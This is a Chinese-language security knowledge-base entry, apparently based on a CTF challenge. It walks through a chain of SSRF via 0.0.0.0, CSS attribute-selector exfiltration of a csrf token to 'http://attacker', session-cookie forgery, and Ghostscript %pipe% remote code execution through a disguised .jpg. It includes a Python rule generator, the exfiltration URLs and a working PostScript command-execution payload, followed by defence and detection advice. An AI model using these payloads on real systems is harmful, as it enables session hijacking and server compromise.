---
id: web-generic-auth-ssrf-localhost-login-css-csrf-session-cookie
title: 本地网络限定功能外打链：SSRF 用 0.0.0.0 代 localhost 登录并触发 CSS 注入，外带 csrf（=会话 Cookie）伪造本地会话后访问本地上传，再以伪装图片触发 Ghostscript RCE
type: scenario
domain: web
path: web/generic/auth
technique: ssrf-localhost-login-css-csrf-session-cookie-hijack
tags:
- web
- ssrf
- css-injection
- xs-leaks
- csrf
- cookie
- session-hijack
- localhost
- session
- auth-bypass
- ctf
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1409
  verified_at: '2026-12-20T06:16:56+08:00'
  notes: 已对照原文核对 SSRF 代 localhost 登录→CSS 属性选择器外带 csrf→Cookie 伪造→上传伪装 jpg→Ghostscript %pipe% 命令执行整条链；未实测
url: /docs/web/generic/auth/web-generic-auth-ssrf-localhost-login-css-csrf-session-cookie/
draft: false
kb_aliases:
- SSRF 代 localhost 登录
- CSS 注入窃取 csrf 伪造 Cookie
- 仅本地网络可用功能绕过
- 本地限定功能 SSRF 绕过
- localhost 会话伪造
- CGISESSID 伪造
---

## 一句话结论

当应用把“仅本地网络可用”的功能（如上传）绑定在“登录来源是 localhost”的会话上时，攻击者可以用 SSRF 以 `http://0.0.0.0/...` 绕过 `127`/`::1`/`local` 关键词黑名单，让服务端自己从 localhost 登录出一个“本地会话”；再把同一 SSRF 指向存在 CSS 注入（`<style>` 内原样回显 base64 `css` 参数）的预览页，用 CSS 属性选择器把该会话页面上的 csrf 隐藏域值逐字符外带；由于该应用的 csrf 值与会话 Cookie（CGISESSID）同值，把外带值写进自己浏览器 Cookie 即接管这个本地会话，解锁上传功能，最后上传伪装成 jpg 的 PostScript 触发 Ghostscript `%pipe%` 命令执行。

## 原理

- **本地限定校验只看登录来源**：位置受限的功能只对“从 local network（localhost）登录”的会话开放。公网修改 `X-Forwarded-For` 等请求头无效；但由服务端自身发起的请求天然来自 `127.0.0.1`，于是 SSRF 本身就是绕过入口——先让服务端以攻击者自己的账号在 localhost 登录一次，得到“本地登录”的会话。
- **0.0.0.0 绕过关键词黑名单**：URL 过滤只拦字符串里出现的 `127`、`::1`、`local`，不解析/规范化地址；在 Linux 上 `connect()` 到 `0.0.0.0` 会落到本机回环，等价访问 localhost，且字面量不含任何被拦关键词。
- **截图型 SSRF 仍能触发外带**：截图功能由服务端浏览器访问 URL 并只返回截图——虽然读不到响应体，但页面里的子资源请求（`background: url(...)`）会真实发生，足以充当 CSS 外带的触发端。
- **CSS 注入点**：消息预览接口把 base64 编码的 `css` 参数解码后原样拼进 `<style>`；消息内容里的 `<>` 被转义不能打 HTML，但 `input[value^="..."] { background: url(...) }` 这类 CSS 规则有效，且预览页带 `<input type="hidden" name="csrf" value="...">`。
- **属性选择器逐字符外带**：为每个候选字符生成一条规则，浏览器只加载匹配规则对应的 URL，按回连即得下一位；前缀 `input[value^="<前缀><候选>"]` 推进中途卡住时，改用后缀 `input[value$="<候选><后缀>"]` 从尾部反向补齐。
- **csrf 与会话 Cookie 同值**：该应用把 csrf 隐藏域直接设成与 `CGISESSID` 相同的值（浏览器 Cookie `CGISESSID=<22位hex>` 与预览页 csrf 一致），因此泄露 csrf 等于泄露会话 ID；把 Cookie 改成该值即可在攻击者浏览器里冒用这个“本地登录”会话，无需密码或令牌。
- **触发顺序**：消息预览页需要已登录会话，服务端浏览器带第一步 localhost 登录态访问 `?css=<base64>&action=msgadm2` 即可渲染并执行恶意 CSS；拿到本地会话 Cookie 后，攻击者自己的浏览器菜单才出现仅本地网络可见的上传入口。
- **末端 RCE**：上传内容不受真实类型校验，任意内容存成 `.jpg`；页面“Convert to GIF format”调用 ImageMagick `convert`（报错回显 `/images/<hash>.jpg` 与 convert 报错），对 PostScript 内容交给 Ghostscript，`/OutputFile (%pipe%$(cmd)) currentdevice putdeviceprops` 即以 Web 进程身份执行 shell 命令。

## 触发条件

- 存在服务端主动访问用户 URL 的能力（截图、预览、抓取等），且该客户端/浏览器组件在多次请求间保留 Cookie（同一上下文）。
- 敏感功能仅对“本地网络登录”的会话开放，其校验停留在登录来源/会话标记，不做敏感操作的再认证。
- URL 过滤是关键词黑名单（如 `127`、`::1`、`local`），未解析规范化 IP，且 `0.0.0.0` 等回环等价写法可达。
- 站内有把用户可控 CSS 原样输出到 `<style>` 的注入点，页面同时存在可被属性选择器匹配的秘密（如 csrf 隐藏域）。
- 该秘密与会话 Cookie 同值或可直接充当会话标识。
- CSP 未禁止外域图片/background 请求（或外带域在白名单内）。
- 上传接口不校验真实文件类型，且服务端用 ImageMagick/Ghostscript 处理（末端 RCE 条件）。

## 利用步骤

1. 注册并登录普通账号，查看菜单：消息预览（Message to admin，Normal/Emergency）、截图（输入 URL 返回截图）、上传（仅本地网络登录可见）。
2. 审计消息预览：`?css=<base64>&msg=...&action=msgadm2` 将 css 解码后写入 `<style>`；`<>` 被转义不能打 HTML，但 CSS 可注入；页面含隐藏域 `<input type="hidden" name="csrf" value="...">`。
3. 对照自己的 `Cookie: CGISESSID=<值>` 与预览页 csrf 隐藏域的 value，确认同值（泄露 csrf 即泄露会话 ID）。
4. 确认截图功能的 URL 黑名单（`127`、`::1`、`local`）；改用 `http://0.0.0.0/` 访问 localhost 验证绕过。
5. **SSRF 代本地登录**：让截图组件访问 `http://0.0.0.0/?user=<user>&pass=<pass>&action=login`，在服务端浏览器中建立该账号从 localhost 登录的会话。
6. **SSRF 触发 CSS 外带**：把 16 条 `input[value^="<已知前缀><候选hex>"] { background: url(http://attacker/?csrf=<前缀><候选>) }` 做 base64 作为 `css`，让截图组件访问 `http://0.0.0.0/?css=<base64>&action=msgadm2`；按回连逐位推进，前缀停滞后改用 `input[value$="<候选hex><已知后缀>"]` 从尾部补齐，恢复 22 位 csrf。
7. 把恢复出的 csrf 作为 `CGISESSID` Cookie 写入攻击者浏览器 → 刷新后菜单出现上传入口（已冒用“本地登录”会话）。
8. 上传任意内容（如文本）为 .jpg，页面出现 `/images/<hash>.jpg` 与“Convert to GIF format”链接，触发后报错暴露 `convert: ...`（ImageMagick）。
9. 上传伪装成 .jpg 的 PostScript：`%!PS ... mark /OutputFile (%pipe%$(ls <flag 目录>)) currentdevice putdeviceprops`，触发 Convert 执行命令；把 `ls` 换成 `cat` 读取 flag 文件。

## PoC

```python
# CSS 属性选择器外带规则生成（css 参数需 base64）
import base64

def css_rules(known, suffix=False, server="http://attacker"):
    lines = []
    for c in "0123456789abcdef":
        if suffix:
            probe = c + known  # 从尾部反向补齐：input[value$="<候选><已知后缀>"]
            sel = f'input[value$="{probe}"]'
        else:
            probe = known + c  # 从头部推进：input[value^="<已知前缀><候选>"]
            sel = f'input[value^="{probe}"]'
        lines.append(f'{sel} {{background: url({server}/?csrf={probe})}}')
    return base64.b64encode("\n".join(lines).encode()).decode()

# 关键请求（均经截图型 SSRF，且 0.0.0.0 绕过 127/::1/local 黑名单）：
#   1) http://0.0.0.0/?user=<user>&pass=<pass>&action=login      # 服务端以 localhost 登录
#   2) http://0.0.0.0/?css=<base64规则>&action=msgadm2          # 截图组件渲染并加载外带 URL
# 回连 /?csrf=<probe> 出现即命中，推进下一位；前缀停滞时换 suffix=True 从尾部补齐
# 拿到完整 22 位 csrf 后：浏览器设置 Cookie: CGISESSID=<csrf> -> 出现上传入口
```

上传的伪装 .jpg 内容（PostScript，触发 Convert to GIF 时由 Ghostscript 执行）：

```postscript
%!PS
userdict /setpagedevice undef
legal
{ null restore } stopped { pop } if
legal
mark /OutputFile (%pipe%$(ls /var/www/html/FLAG/)) currentdevice putdeviceprops
```

把 `$(ls ...)` 换成 `$(cat <flag 文件路径>)` 即读出 flag。

## 变体与关联

- 原语拆解：[[web-generic-xs-leaks-css-attribute-selector-exfil]]（CSS 属性选择器逐字符外带，含 `[value$=...]` 后缀变体）、[[web-generic-auth-csrf-equals-session-id-cookie-impersonation]]（csrf 与会话 Cookie 同值的 Cookie 伪造）、[[web-generic-ssrf-zero-ipv4-loopback-blacklist-bypass]]（0.0.0.0 绕过回环黑名单）、[[web-generic-file-upload-ghostscript-ps-pipe-command-execution]]（伪装图片 + Ghostscript `%pipe%` RCE）。
- 同类链：[[web-generic-csrf-rpo-css-selector-side-channel]]（CSRF + RPO + CSS 侧信道窃取管理员 token，同样靠 CSS 条件匹配 + 外连回传，但不经 SSRF/本地会话）；[[web-generic-auth-host-header-localhost-auth-bypass]]（Host 头伪装 localhost）；[[ctf-web-x-client-ip-loopback-admin-url-file-scheme-ssrf]]（伪造回环头进入仅本机可达的管理功能）。
- 变体：截图组件不保留跨请求 Cookie 时，把登录与预览串联到同一浏览器上下文（如在同一 URL 链/同一 profile 的浏览器中依次访问）；无属性选择器可用时改用 `:has()/:valid` 等 oracle；`0.0.0.0` 被拦时尝试 `127.1`、整数/八进制/十六进制 IP、`[::]` 或 DNS 重绑定。
- 边界：截图仅为纯 HTTP 抓取、不解析/不加载 CSS 子资源时外带不成立；CSRF 未与会话同值时链路退化为需另找会话泄露；CSP 禁外域或 GS 被 policy 限制时相应步骤失败。

## 检测与防御

- **SSRF 防护**：解析 URL 并把 IP 规范化后判断回环/内网（覆盖 `0.0.0.0`、短写、整数、八进制、IPv6 映射/未指定地址），限制协议/端口，禁用自动重定向，避免关键词黑名单。
- **权限设计**：不要以“登录来源是本地网络”作为敏感功能的信任根；敏感操作要求重新认证/二次校验，用独立鉴权入口或网络隔离；服务端会话与来源绑定需强校验并轮换。
- **CSS 注入**：对用户可控 CSS 做白名单/转义或放入无秘密的沙箱页面；CSP 限制 `style-src`/`img-src`，避免 `background:url` 外域请求。
- **令牌设计**：CSRF token 必须独立随机、与 session id 无关；泄露任何页面令牌不得等价会话凭据；Cookie 设 HttpOnly/SameSite 并随登录/敏感操作轮换。
- **上传与转换**：校验真实类型/魔数并重编码；ImageMagick 用 policy.xml 禁用 PS/EPS/PDF/MSL 及 pipe/URL 协议；Ghostscript 升级并保持 `-dSAFER`；转换在隔离、低权限、无出网容器运行。
- **检测**：短时间对同一接口大量带 `css=`/align 参数的访问；预览响应出现 `input[value^=`、`background:url`、`$=` 等模式；服务端进程发起对 `0.0.0.0`/回环的截图/抓取请求；convert/gs 子进程派生 shell 或异常外联。
